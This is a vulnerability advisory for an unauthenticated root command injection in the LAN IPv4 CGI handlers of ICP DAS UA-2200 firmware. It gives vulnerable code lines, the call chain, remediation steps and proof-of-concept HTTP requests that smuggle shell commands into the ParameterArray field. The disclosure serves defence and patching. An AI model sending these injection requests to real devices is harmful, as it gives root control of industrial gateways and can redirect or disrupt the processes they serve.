# [CVE-TBD] ICP DAS UA-2200 1.5.6.5 Unauthenticated OS Command Injection in LAN IPv4 Configuration (CWE-78)

## VulDB Submission Fields

- Vendor: ICP DAS
- Product: UA-2200
- Version or Commit: 1.5.6.5
- Vulnerability: OS Command Injection (CWE-78)
- Advisory / Exploit URL: https://github.com/Zimo-666/cves/tree/main/icpdas-ua-2200/01-lan-ipv4-static-command-injection
- Description:

```
An OS command injection vulnerability was discovered in ICP DAS UA-2200 firmware v1.5.6.5, and the same defect is present in v1.5.8.7 Beta. The CGI handlers Lan1_SetIpv4StaticIp and Lan2_SetIpv4StaticIp build a shell command from the ParameterArray query parameter without quoting or validating the address, netmask and gateway fields. On the connman generation the handler calls execSync("ipv4set eth0 static " + Parameter[0] + " " + Parameter[1] + " " + Parameter[2]); on the NetworkManager generation, selected when /etc/os-release reports VERSION_ID 20.04, the handler calls execSync("nmcli con mod \"eth0\" ipv4.method manual ipv4.addr " + Parameter[0] + "/" + netmaskToPrefix(Parameter[1]) + " ipv4.gateway " + Parameter[2]). The /CGI endpoint performs no authentication. Reproduction: GET /CGI?RestApi=Lan1_SetIpv4StaticIp&ParameterArray=192.168.1.10;id>/dev/shm/inj.txt;#$255.255.255.0$192.168.1.1 returns HTTP/1.1 200 OK and executes id, writing "uid=0(root) gid=0(root) groups=0(root)" to /dev/shm/inj.txt; the same payload works against Lan2_SetIpv4StaticIp and against both code generations. Proposed CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8).
```

---

## Technical Disclosure

### Summary

Two CGI handlers that configure the LAN interfaces pass user-controlled addressing data straight into
a shell command. `/app/Web/Server/ArmAngstromInstructionSet.js` contains two implementations of each
handler and picks one at call time:

```js
this.Lan1_SetIpv4StaticIp = function (Parameter) {
  return OSID === "20.04"
    ? ArmAngstromInstructionSet.prototype._Lan1_SetIpv4StaticIp_Nmcli_(Parameter)
    : ArmAngstromInstructionSet.prototype._Lan1_SetIpv4StaticIp_(Parameter);
};
```

`OSID` is read at module load from `VERSION_ID` in `/etc/os-release`.

```js
/* line 1845 - connman generation */
execSync("ipv4set eth0 static " + Parameter[0] + " " + Parameter[1] + " " + Parameter[2]);

/* line 1917 - connman generation, second interface */
execSync("ipv4set eth1 static " + Parameter[0] + " " + Parameter[1] + " " + Parameter[2]);

/* line 2022 - NetworkManager generation */
execSync("nmcli con mod \"" + Cable_1 + "\" ipv4.method manual ipv4.addr " + Parameter[0] +
         "/" + netmaskToPrefix(Parameter[1]) + " ipv4.gateway " + Parameter[2]);

/* line 2099 - NetworkManager generation, second interface */
execSync("nmcli con mod \"" + Cable_2 + "\" ipv4.method manual ipv4.addr " + Parameter[0] +
         "/" + netmaskToPrefix(Parameter[1]) + " ipv4.gateway " + Parameter[2]);
```

`execSync` runs the string through `/bin/sh -c`, so a semicolon terminates the intended command and
everything after it is executed as root.

### Affected Product and Firmware

- Vendor: ICP DAS
- Product: UA-2200 (UA Series IIoT Communication Server; the same application package is published for UA-5200 / UA-7200)
- Firmware: **1.5.6.5**, released 2026-06-30, SHA-256 `6dd62463e43994a9f83a224f5949239c16615465fe7de302c14c4cefc04cca35`
- Also reproduced on **1.5.8.7 Beta**, SHA-256 `2eca8490b74b55c5de0de0d81a3d2d1c8dc085ac1640f09e3fe38f811131ed4e`
- Component: `/app/Web/Server/ArmAngstromInstructionSet.js` (186,485 bytes, SHA-256 `16b0b2e94328ca2e8c7d3805df30513042b3b364c2ca588234a46669a363fe6e`)
- Service unit: `Nodejs.service` -> `/app/DBus/WebUi.sh` -> `/app/Web/node /app/Web/app.js`, no `User=` (root)
- Status: 1.5.6.5 is the current official firmware on the vendor download page at the time of research; 1.5.8.7 is published as Beta

### Vulnerability Details and Root Cause

- Type: OS Command Injection (**CWE-78**)
- Vulnerable functions: `_Lan1_SetIpv4StaticIp_`, `_Lan2_SetIpv4StaticIp_`,
  `_Lan1_SetIpv4StaticIp_Nmcli_`, `_Lan2_SetIpv4StaticIp_Nmcli_`
- Root cause: the three addressing fields (IP, netmask, gateway) are concatenated into a shell
  command string with no quoting and no character validation. The only transformation applied is
  `netmaskToPrefix()`, which merely converts a dotted netmask into a prefix length; it does not
  reject shell metacharacters in the other two fields.
- Reachable pre-authentication: `/CGI` dispatches `CommandFunction[RestApi](ParameterArray)` with no
  session or credential check anywhere in `app.js`.

```js
/* /app/Web/Server/ArmAngstromInstructionSet.js:1845 */
execSync("ipv4set eth0 static " + Parameter[0] + " " + Parameter[1] + " " + Parameter[2]);
```

### Vulnerable Component / Function / Call Chain

```
HTTP GET /CGI?RestApi=Lan1_SetIpv4StaticIp&ParameterArray=<p0>$<p1>$<p2>
  -> app.js app.get('/CGI')
  -> req.query.ParameterArray.split('$')
  -> CommandFunction['Lan1_SetIpv4StaticIp'](Parameter)
  -> OSID === "20.04" ? _Lan1_SetIpv4StaticIp_Nmcli_ : _Lan1_SetIpv4StaticIp_
  -> child_process.execSync("... " + Parameter[0] + " ...")
  -> /bin/sh -c "<assembled string>"   as root
```

The resulting shell line for the NetworkManager generation is:

```
nmcli con mod "eth0" ipv4.method manual ipv4.addr 10.1.1.1;id>/dev/shm/n1.txt;#/24 ipv4.gateway 10.1.1.1
```

### Authentication Requirements and Attack Conditions

- Authentication: **none**
- Position: any host that can reach TCP 80 (or 8443 when HTTPS is enabled)
- Input constraint: `ParameterArray` is split on `$`, so a payload cannot contain `$`. Semicolon and
  `#` are sufficient.
- Constraint specific to the NetworkManager generation: `Parameter[1]` must be a dotted netmask with
  at least one zero octet, otherwise `netmaskToPrefix()` throws before `execSync` is reached. A valid
  `255.255.255.0` satisfies it.

### Proof of Concept and Reproduction

```
[Step 1] Control: a normal configuration, no side effect.
GET /CGI?RestApi=Lan1_SetIpv4StaticIp&ParameterArray=192.168.1.10$255.255.255.0$192.168.1.1 HTTP/1.1
Host: <target>

Expected: HTTP/1.1 200 OK with the execSync result object.

[Step 2] Injection on the connman generation.
GET /CGI?RestApi=Lan1_SetIpv4StaticIp&ParameterArray=192.168.1.10;id>/dev/shm/inj.txt;#$255.255.255.0$192.168.1.1 HTTP/1.1
Host: <target>

Expected: HTTP/1.1 200 OK; /dev/shm/inj.txt on the device contains
          uid=0(root) gid=0(root) groups=0(root)

[Step 3] Injection on the NetworkManager generation (same endpoint, VERSION_ID 20.04).
GET /CGI?RestApi=Lan1_SetIpv4StaticIp&ParameterArray=10.1.1.1;id>/dev/shm/n1.txt;#$255.255.255.0$10.1.1.1 HTTP/1.1
Host: <target>

Expected: HTTP/1.1 200 OK; /dev/shm/n1.txt contains uid=0(root)

[Step 4] Second interface.
GET /CGI?RestApi=Lan2_SetIpv4StaticIp&ParameterArray=192.168.2.10;id>/dev/shm/inj2.txt;#$255.255.255.0$192.168.2.1 HTTP/1.1
Host: <target>

Expected: HTTP/1.1 200 OK; /dev/shm/inj2.txt contains uid=0(root)
```

The HTTP body may be `false` on the NetworkManager generation because the follow-up `nmcli con up`
command fails on a test system; the injected command has already run inside the first `execSync`, so the
return value does not indicate whether the injection succeeded.

### Observed Results and Evidence

| Case | Result |
|---|---|
| connman generation, LAN1 | 200; `/dev/shm/inj_lan1.txt` = `uid=0(root) gid=0(root) groups=0(root)` |
| NetworkManager generation, LAN1 | 200; `/dev/shm/n1.txt` = `uid=0(root) gid=0(root) groups=0(root)` |
| connman generation, LAN2 | 200; `uid=0(root) gid=0(root) groups=0(root)` |
| same four cases on 1.5.8.7 Beta | identical results |

### Security Impact

Unauthenticated command execution as root. Independently of the shell injection, the same handler is
the device's legitimate way to change LAN addressing, so an attacker can also point the default
gateway at a host they control and intercept or alter the Modbus, MQTT and OPC UA traffic that the
gateway relays, or move the device to an unreachable address to disrupt the controlled process.

### CWE and CVSS Vector

- CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')
- CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H - **8.8** (High)

### Related CVEs / Novelty Analysis

CVE-2026-84059 describes an OS command injection in `/CGI?RestApi=SetHostname`, i.e. in
`ArmAngstromInstructionSet._SetHostname_` where the hostname argument is appended to `hostname `.
The present issue is in four different functions of the same file, uses different commands
(`ipv4set`, `nmcli`), different parameters and a different fix (validate the IPv4/netmask/gateway
trio and call `execFile` instead of `execSync`). It is therefore a separate vulnerability, not a
variant of CVE-2026-84059.

Searches performed on 2026-11-18: NVD API 2.0 for `ICP DAS`, `UA-2200`, `UA-5200`, `UA-7200`;
GitHub code search for `ArmAngstromInstructionSet` and `ICP DAS`; web searches for the model name
combined with command injection and for the handler names. No public report of this issue was found.

### Suggested Remediation

1. Replace every string-concatenated `execSync` in these handlers with
   `execFile('ipv4set', ['eth0', 'static', ip, mask, gw])` / `execFile('nmcli', [...])`.
2. Validate the three fields before use: parse `ip` and `gw` with `net.isIPv4()`, accept only
   `255.255.255.0`-style masks with a contiguous prefix, and reject anything else.
3. Apply the same treatment to the other handlers in the same file that interpolate `ParameterArray`
   into shell commands.
4. Require an authenticated privileged session for `/CGI` as a whole.

### Disclosure Status

- Reported to the vendor: yes
- CVE assigned: no (`CVE-TBD`)
- Publicly disclosed: via this advisory
